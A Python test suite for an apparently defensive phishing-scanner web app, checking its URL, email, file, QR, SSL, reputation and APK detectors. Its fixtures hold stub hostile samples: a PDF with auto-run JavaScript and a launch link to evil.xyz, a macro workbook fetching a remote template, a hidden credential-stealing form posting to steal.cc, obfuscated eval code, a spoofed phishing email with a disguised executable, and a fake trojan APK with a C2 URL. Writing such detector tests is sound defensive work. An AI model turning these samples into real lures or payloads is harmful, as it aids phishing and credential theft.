import io
import json
import os
import sys
import zipfile
from unittest.mock import MagicMock, patch

import pytest
import qrcode

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import app as phish_app
import qr_decoder
import scanners
import security


@pytest.fixture
def client():
    phish_app.app.config["TESTING"] = True
    with phish_app.app.test_client() as c:
        yield c


def _make_qr_bytes(payload: str, fmt: str = "PNG") -> bytes:
    img = qrcode.make(payload).convert("RGB")
    buf = io.BytesIO()
    img.save(buf, format=fmt)
    return buf.getvalue()


def _make_zip_bytes(entries: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in entries.items():
            zf.writestr(name, content)
    return buf.getvalue()


def test_all_pages_render_200(client):
    routes = [
        "/", "/demo", "/dashboard",
        "/scan/url", "/scan/email", "/scan/eml",
        "/scan/file", "/scan/qr", "/scan/ssl",
        "/scan/reputation", "/scan/apk",
    ]
    for route in routes:
        resp = client.get(route)
        assert resp.status_code == 200, f"Route {route} returned {resp.status_code}"


def test_qr_decoder_roundtrip():
    for payload in [
        "https://google.com",
        "http://paypal-security-update.com/login?user=victim",
        "HELLO WORLD 123",
    ]:
        png_bytes = _make_qr_bytes(payload, "PNG")
        decoded = qr_decoder.decode_qr_bytes(png_bytes)
        assert decoded == [payload]

    jpg_bytes = _make_qr_bytes("https://github.com/phishguard", "JPEG")
    assert qr_decoder.decode_qr_bytes(jpg_bytes) == ["https://github.com/phishguard"]


def test_file_scanner_pdf_js_and_clean(client):
    clean_pdf = b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF"
    resp = client.post("/api/scan/file", data={"file": (io.BytesIO(clean_pdf), "report.pdf")}, content_type="multipart/form-data")
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["status"] == "Safe"
    assert data["score"] <= 25

    mal_pdf = b"%PDF-1.4\n1 0 obj\n<< /OpenAction 2 0 R /JS (app.alert('pwn')) /Launch /URI (http://evil.xyz/login) >>\nendobj\n%%EOF"
    resp2 = client.post("/api/scan/file", data={"file": (io.BytesIO(mal_pdf), "invoice.pdf")}, content_type="multipart/form-data")
    assert resp2.status_code == 200
    data2 = resp2.get_json()
    assert data2["status"] == "Dangerous"
    assert data2["score"] > 65


def test_file_scanner_magic_mismatch_double_ext_and_macros(client):
    fake_pdf = b"MZ\x90\x00\x03\x00\x00\x00" + os.urandom(512)
    resp = client.post("/api/scan/file", data={"file": (io.BytesIO(fake_pdf), "invoice.pdf")}, content_type="multipart/form-data")
    data = resp.get_json()
    assert resp.status_code == 200
    assert data["score"] >= 55
    assert any("Mismatch" in f["label"] or "Executable" in f["label"] for f in data["factors"] if not f["safe"])

    resp_dbl = client.post("/api/scan/file", data={"file": (io.BytesIO(fake_pdf), "invoice.pdf.exe")}, content_type="multipart/form-data")
    data_dbl = resp_dbl.get_json()
    assert data_dbl["status"] == "Dangerous"

    macro_xlsm = _make_zip_bytes({
        "[Content_Types].xml": b"<Types></Types>",
        "xl/vbaProject.bin": b"\x00VBA\x00macro",
        "xl/_rels/workbook.xml.rels": b'<Relationships><Relationship TargetMode="External" Target="http://evil.top/payload.dotm"/></Relationships>',
    })
    resp_xlsm = client.post("/api/scan/file", data={"file": (io.BytesIO(macro_xlsm), "budget.xlsm")}, content_type="multipart/form-data")
    data_xlsm = resp_xlsm.get_json()
    assert data_xlsm["status"] == "Dangerous"
    assert any("Macro" in f["label"] for f in data_xlsm["factors"] if not f["safe"])


def test_file_scanner_encrypted_zip():
    # Craft minimal ZIP local header + central directory with general purpose bit 0 (encrypted) set
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("payload.exe", b"MZ" + b"A" * 50)
    raw = bytearray(buf.getvalue())
    # Set encryption flag bit (0x01) at local header offset 6 and central dir offset
    raw[6] |= 0x01
    cd_idx = raw.find(b"PK\x01\x02")
    assert cd_idx != -1
    raw[cd_idx + 8] |= 0x01
    res = scanners.scan_file_bytes(bytes(raw), "secret.zip")
    assert res["status"] == "Dangerous"
    assert any("Password-Protected" in f["label"] for f in res["factors"])


def test_qr_endpoint_phishing_and_safe(client):
    qr_phish = _make_qr_bytes("https://paypal-security-update.com/verify")
    resp = client.post("/api/scan/qr", data={"file": (io.BytesIO(qr_phish), "phish_qr.png")}, content_type="multipart/form-data")
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["status"] == "Dangerous"
    assert data["payloads"] == ["https://paypal-security-update.com/verify"]

    qr_safe = _make_qr_bytes("https://google.com")
    resp2 = client.post("/api/scan/qr", data={"file": (io.BytesIO(qr_safe), "safe_qr.png")}, content_type="multipart/form-data")
    assert resp2.status_code == 200
    data2 = resp2.get_json()
    assert data2["status"] == "Safe"


def test_ssl_analyzer_mocked(client):
    fake_cert = {
        "issuer": ((("commonName", "Test Self-Signed"),),),
        "subject": ((("commonName", "Test Self-Signed"),),),
        "subjectAltName": (("DNS", "otherdomain.com"),),
        "notBefore": "Jan 01 00:00:00 2020 GMT",
        "notAfter": "Jan 01 00:00:00 2021 GMT",
    }
    mock_ssock = MagicMock()
    mock_ssock.getpeercert.side_effect = lambda binary_form=False: b"" if binary_form else fake_cert
    mock_ssock.version.return_value = "TLSv1.3"
    mock_ssock.__enter__.return_value = mock_ssock

    mock_sock = MagicMock()
    mock_sock.__enter__.return_value = mock_sock

    with patch("scanners.socket.create_connection", return_value=mock_sock), \
         patch("scanners.ssl.create_default_context") as mock_ctx:
        mock_ctx.return_value.wrap_socket.return_value = mock_ssock
        resp = client.post("/api/scan/ssl", json={"target": "example.com", "port": 443})
        assert resp.status_code == 200
        data = resp.get_json()
        assert data["status"] == "Dangerous"
        assert data["certificate"]["self_signed"] is True
        assert data["certificate"]["domain_match"] is False


def test_reputation_checker_typosquat_and_ip(client):
    resp = client.post("/api/scan/reputation", json={"target": "paypa1-secure.xyz"})
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["score"] > 50
    assert any("Typosquatting" in f["label"] for f in data["factors"] if not f["safe"])

    resp_ip = client.post("/api/scan/reputation", json={"target": "127.0.0.1"})
    assert resp_ip.status_code == 200
    assert resp_ip.get_json()["reputation"]["kind"] == "ip"


def test_webpage_obfuscation_and_redirect_analysis():
    hop = MagicMock()
    hop.url = "http://short.ly/abc"
    hop.status_code = 302

    main_resp = MagicMock()
    main_resp.status_code = 200
    main_resp.url = "https://evil-login-portal.xyz/auth"
    main_resp.history = [hop]
    main_resp.text = (
        '<html><head><meta http-equiv="refresh" content="0;url=http://steal.cc"></head>'
        '<body><form style="display:none" action="http://steal.cc/post"><input type="password"></form>'
        '<script>eval(atob("YWxlcnQoMSk=")); atob("Mg=="); String.fromCharCode(65);</script></body></html>'
    )

    bot_resp = MagicMock()
    bot_resp.status_code = 200
    bot_resp.text = "<html><body>Normal blog page</body></html>"

    security.scan_cache.cache.clear()
    with patch("requests.get", side_effect=[main_resp, bot_resp]):
        res = security.fetch_and_analyze_html("http://short.ly/abc")
        joined = " | ".join(res["threats"])
        assert "Cross-domain redirect" in joined
        assert "Hidden HTML form" in joined
        assert "JavaScript obfuscation" in joined
        assert "Password credential harvesting" in joined


def test_email_scam_and_eml_dkim_and_attachment(client):
    scam_resp = client.post("/api/scan/email", json={
        "email": "Congratulations! You won $5000 lottery prize. Send a gift card fee immediately to claim your reward!"
    })
    assert scam_resp.status_code == 200
    scam_data = scam_resp.get_json()
    assert scam_data["score"] > 50
    assert "Scam" in scam_data.get("threat_category", "")

    eml_raw = (
        b"From: security@paypal.com\r\n"
        b"Reply-To: hacker@evil-mail.xyz\r\n"
        b"To: victim@example.com\r\n"
        b"Subject: Urgent Action Required\r\n"
        b"Authentication-Results: spf=fail; dkim=fail; dmarc=fail\r\n"
        b"MIME-Version: 1.0\r\n"
        b"Content-Type: multipart/mixed; boundary=\"BOUND\"\r\n\r\n"
        b"--BOUND\r\nContent-Type: text/plain\r\n\r\n"
        b"Your account is suspended. Open the attached PDF.\r\n"
        b"--BOUND\r\nContent-Type: application/pdf; name=\"statement.pdf\"\r\n"
        b"Content-Disposition: attachment; filename=\"statement.pdf\"\r\n\r\n"
        b"MZ\x90\x00FAKE_EXE_PAYLOAD\r\n"
        b"--BOUND--\r\n"
    )
    eml_resp = client.post("/api/scan/eml", data={"file": (io.BytesIO(eml_raw), "phish.eml")}, content_type="multipart/form-data")
    assert eml_resp.status_code == 200
    eml_data = eml_resp.get_json()
    assert eml_data["status"] == "Dangerous"
    assert eml_data["header_analysis"]["dkim_status"] == "FAIL"
    assert eml_data["header_analysis"]["spf_status"] == "FAIL"
    assert eml_data["header_analysis"]["dmarc_status"] == "FAIL"


def test_apk_scanner_malicious_and_benign(client):
    mal_apk = _make_zip_bytes({
        "AndroidManifest.xml": b"android.permission.READ_SMS android.permission.SYSTEM_ALERT_WINDOW android.permission.BIND_ACCESSIBILITY_SERVICE",
        "classes.dex": b"DexClassLoader SmsManager com.appsflyer http://c2-evil-server.xyz/steal",
    })
    resp = client.post("/api/scan/apk", data={"file": (io.BytesIO(mal_apk), "banking_trojan.apk")}, content_type="multipart/form-data")
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["status"] == "Dangerous"
    assert "android.permission.READ_SMS" in data["permissions"]
    assert "AppsFlyer Analytics" in data["trackers"]

    safe_apk = _make_zip_bytes({
        "AndroidManifest.xml": b"android.permission.INTERNET",
        "classes.dex": b"com.example.calculator MainActivity",
    })
    resp2 = client.post("/api/scan/apk", data={"file": (io.BytesIO(safe_apk), "calc.apk")}, content_type="multipart/form-data")
    assert resp2.status_code == 200
    assert resp2.get_json()["status"] == "Safe"
